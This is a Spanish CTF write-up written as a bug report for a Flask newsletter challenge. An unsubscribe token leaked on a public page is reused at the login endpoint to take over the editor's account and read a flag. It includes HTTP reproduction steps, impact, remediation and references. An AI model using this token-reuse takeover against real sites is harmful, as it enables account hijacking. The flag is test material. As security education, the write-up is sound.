# Reto cid 96 · Web · «La cámara del nido: Boletín Colibrí» (50 pts)

- **Evento:** CTF Noche Bug-ena de VDP.DO · Grupo AREPATECH
- **Copia del grupo:** `https://ff331505ba07.vpd.do`
- **Cuenta:** suscripción propia en la Bandeja de prueba (nombre y correo inventados)
- **Regla rota:** la clave de la cámara del nido solo la ve la editora en su escritorio.
- **Marca / flag:** `VDP{lote8_w24_47cw5qbfs2lx5d}`
- **Nota:** resuelto de forma independiente por nuestro lado; Daniel (@nosedimetuxd) envió el
  reporte **#312** a las 09:10 (Excelente 100 %) y la máquina se apagó. No se envió duplicado.

---

## 01 Resumen

Boletín Colibrí es un sitio Flask con suscripción por correo (sin contraseña) y una **Bandeja de
prueba** por navegador. Al suscribirse llegan dos correos: la bienvenida con un enlace de entrada
`/entrar/enlace?t=<token>` y el último número con un enlace de baja `/baja?t=<token>`.

Los dos tokens son valores firmados (formato itsdangerous) cuyo contenido visible en base64 es
`{"correo": <email>, "envio": <id>}`. **Comparten el mismo formato y la misma firma, y solo cambia
el campo `envio`**. El servidor **no liga el token a su propósito**: `/entrar/enlace` acepta también
el token generado para `/baja` y autentica la sesión como el correo que contiene el token.

En `/lectores/cartelera` se reproduce públicamente un correo reenviado de la editora, Rosalba
Tibavisco, que incluye en su pie el enlace `https://<host>/baja?t=<token>` con un token válido para
`{"correo":"rosalba@boletincolibri.test","envio":"778ab6"}`. Al usar ese token de baja en
`/entrar/enlace`, la sesión pasa a ser **la de la editora (`uid=1`)** y redirige a `/escritorio`,
donde se muestra la **clave de la cámara del nido**:

`VDP{lote8_w24_47cw5qbfs2lx5d}`

La causa es una **confusión de propósito en tokens firmados reutilizables**: el enlace de baja,
que se comparte y reenvía habitualmente, sirve también como credencial de inicio de sesión (account
takeover de la editora).

## 02 Pasos para reproducir

> Se omiten cookies de sesión y firmas de los tokens. Los tokens completos están publicados en la
> propia página pública `/lectores/cartelera` o en la Bandeja de prueba de la sesión.

### 1) Suscribirse y observar los dos enlaces

```
GET /                              -> 200 (sesión anónima colibri_sesion + _csrf)
POST /suscribirse                  -> 303 a /bandeja
  body urlencoded: _csrf=<csrf> & nombre=<nombre> & correo=<correo inventado>

GET /bandeja                       -> 200 "Bandeja de prueba"
  Correo 1 (Bienvenida):
    https://<host>/entrar/enlace?t=<token>
    payload decodificado: {"correo":"<correo>","envio":"8f9cd2"}
  Correo 2 (N.º 47):
    https://<host>/baja?t=<token>
    payload decodificado: {"correo":"<correo>","envio":"9d2195"}
```

Los dos tokens tienen la misma estructura, el mismo `correo` y distinto `envio`: son parecidos en
formato y firma, y distintos en el identificador de envío.

### 2) Confirmar que `/entrar/enlace` no distingue el propósito

```
GET /entrar/enlace?t=<token del correo de baja>   -> 303 Location: /suscripcion
  Set-Cookie: colibri_sesion=... (contiene uid=<id del suscriptor>)
```

El token emitido para **dejar de recibir el boletín** vale igualmente como enlace de **inicio de
sesión**.

### 3) Tomar el token de la editora publicado en la cartelera

```
GET /lectores                     -> 200 (enlace "Ver lo que pegó don Eliécer")
GET /lectores/cartelera           -> 200
  Correo reenviado por Rosalba Tibavisco (N.º 44) con pie:
  "Para dejar de recibirlo:
   https://<host>/baja?t=eyJjb3JyZW8iOiJyb3NhbGJhQGJvbGV0aW5jb2xpYnJpLnRlc3QiLCJlbnZpbyI6Ijc3OGFiNiJ9.<firma>"
  payload decodificado: {"correo":"rosalba@boletincolibri.test","envio":"778ab6"}
```

### 4) Explotación: entrar como la editora con el token de baja

```
GET /entrar/enlace?t=<token de baja de rosalba@boletincolibri.test>   -> 303 Location: /escritorio
  Set-Cookie: colibri_sesion=... (contiene uid=1, editora)
```

### 5) Leer la clave de la cámara del nido en el escritorio

```
GET /escritorio                   -> 200
  "Buenas, doña Rosalba. El 48 está escrito y todavía no se puede enviar."
  "Clave de la cámara del nido"
  -> VDP{lote8_w24_47cw5qbfs2lx5d}
```

## 03 Impacto

- **Suplantación de la editora:** cualquiera puede iniciar sesión como Rosalba Tibavisco usando un
  enlace de baja que aparece en una página pública del sitio, sin conocer ninguna clave.
- **Exposición de la clave de la cámara del nido y de la ubicación:** el escritorio muestra la
  clave de la cámara del nido, con la que se abre la imagen en vivo y la ubicación del árbol.
- **Material editorial no publicado:** se accede también al borrador del número 48 y a la
  distribución de lectores por municipio.
- **Alcance general:** los pies de los correos del boletín (que se reenvían entre lectores) contienen
  tokens de baja que también sirven como enlaces de inicio de sesión para sus destinatarios; un
  reenvío o una publicación de un correo puede exponer cualquier cuenta.

## 04 Remediación sugerida

- **Ligar cada token a su propósito y audiencia:** incluir en el JSON firmado campos como
  `purpose` (`login`, `baja`, `confirmar`) y `uid`/`correo`, y rechazar en cada endpoint los tokens
  cuyo propósito no coincida. No reutilizar el mismo serializador/namespace para acciones distintas.
- **Tokens de un solo uso con caducidad corta:** validar `max_age` y consumir el token en servidor
  (`jti`/nonce) al usarlo; rotar los ya expuestos.
- **Separar la baja del inicio de sesión:** `/baja` solo debe modificar la suscripción (idealmente
  tras confirmación) y nunca establecer una sesión autenticada; `/entrar/enlace` debe emitirse solo
  desde el flujo de entrada y con enlace de un solo uso.
- **No publicar correos con tokens válidos:** al mostrar reenvíos en la web, eliminar o redactar
  los enlaces del pie; advertir que reenviar el boletín literales expone el token de baja.
- **Monitoreo y límites:** registrar y alertar canjes anómalos de tokens (p. ej. tokens de baja
  usados en el login) y limitar su vigencia.

## 05 Referencias

- OWASP: Authentication Cheat Sheet / Session Management Cheat Sheet.
- CWE-345 (Insufficient Verification of Data Authenticity), CWE-640 (Weak Password Recovery
  Mechanism), CWE-287 (Improper Authentication).
- Documentación de `itsdangerous` (serializadores firmados y `max_age`).
